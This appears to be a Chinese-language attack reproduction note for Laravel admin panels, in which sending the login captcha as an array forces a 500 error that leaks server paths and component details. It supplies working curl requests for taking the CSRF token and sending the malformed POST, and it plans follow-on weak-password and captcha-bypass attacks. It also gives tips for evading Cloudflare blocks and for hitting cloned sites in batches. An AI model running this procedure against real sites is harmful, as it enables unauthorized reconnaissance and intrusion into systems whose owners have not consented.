# Laravel 登录门 captcha 传数组 → 500 回显绝对路径与组件行号

## 前置条件
- 目标为 Laravel 后台管理控制中心；登录页可访问（隐藏登录门路径可先由未鉴权的后台控制器壳路由获得，如 `/admin/index` 回显 `/admin/door-<随机>/login`）。
- 无需任何凭据（匿名）。生产环境未关闭异常详情/未对第三方组件 TypeError 做统一屏蔽。
- 建议用浏览器 UA + `--noproxy '*'`（或经可用代理），避免 fake-ip 劫持；出错页/接口若被 Cloudflare 拦，补 `Accept: application/json`。

## 复现步骤

### 1) 取登录页、CSRF token 与会话 Cookie
```
curl -sk --noproxy '*' -c jar.txt \
 -A "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/131.0 Safari/537.36" \
 "https://<TARGET>/admin/door-<随机串>/login" -o login.html

grep -o 'name="csrf-token" content="[^"]*"' login.html
# 或 meta 形式：<meta name="csrf-token" content="XXXX">
```
记下 csrf-token 值（下称 CSRF），并保留 jar.txt 中的会话 Cookie。

### 2) POST 登录接口，把 captcha 写成数组
```
curl -sk --noproxy '*' -b jar.txt \
 -A "Mozilla/5.0 ..." \
 -H "X-CSRF-TOKEN: <CSRF>" \
 -H "Content-Type: application/json" \
 -X POST "https://<TARGET>/admin/door-<随机串>/login" \
 --data '{"name":"admin","password":"x","captcha":["0000"],"code":""}'
```

### 3) 判据（命中回显）
期望 HTTP 500 且响应体包含类似：
```json
{"status":"error","code":500,"message":"Argument 1 passed to captcha_check must be of the type string, array given, called in /www/wwwroot/site/ on line 50"}
```
从中提取：
- **服务端绝对部署路径**：`/www/wwwroot/site/`
- **vendor 组件**：`mews/captcha`（及其 `CaptchaServiceProvider.php`、行号）
- 调用点函数：`captcha_check(string)`

三个要素任一出现即为信息泄露成立；同时出现路径+组件+行号即完整命中。

## 价值 / 后续利用
- 确认部署目录名（如 `vip4`）与后台子目录，为目录穿越/静态资源路径/日志文件探测提供精确落点（若后续出现任意文件读取/LFI 可直接映射）。
- 确认验证码实现为 `mews/captcha`，可对照该组件已知问题与其 `captcha_check` 签名做针对性验证（例如类型混淆、绕过校验逻辑）。
- 结合「隐藏登录门前缀泄露」条目，直接拿到真实后台登录接口进行弱口令/限速/2FA 强度验证。

## 常见失败原因
- 返回 419 / CSRF token mismatch：token 或会话 Cookie 缺失/过期 —— 先 GET 取新的 meta csrf-token 并按同一 jar 提交。
- 返回 422 校验错误而非 500：该站对 captcha 做了类型校验或已统一异常处理，回显不成立（换其它字符串参数名试数组化，如 `code[]=`、`name[]=`）。
- 返回 Cloudflare 挑战/403：补桌面 UA、`Accept: application/json`、Referer，或换出口 IP。
- 返回纯 SPA 外壳：fake-ip 劫持，改 `--noproxy '*'` 或 `--resolve` 钉真实 IP。
- POST 被表单提交(application/x-www-form-urlencoded)接受而 JSON 不行：改用 `captcha[]=0000` 的表单编码形式。

## 说明
本手法本质是「Laravel 生产环境将第三方组件 TypeError 详情回显」。与本类目标同栈（同一套后台代码、mews/captcha 组件）的克隆站/站群，可批量同法触发取部署路径与组件版本。
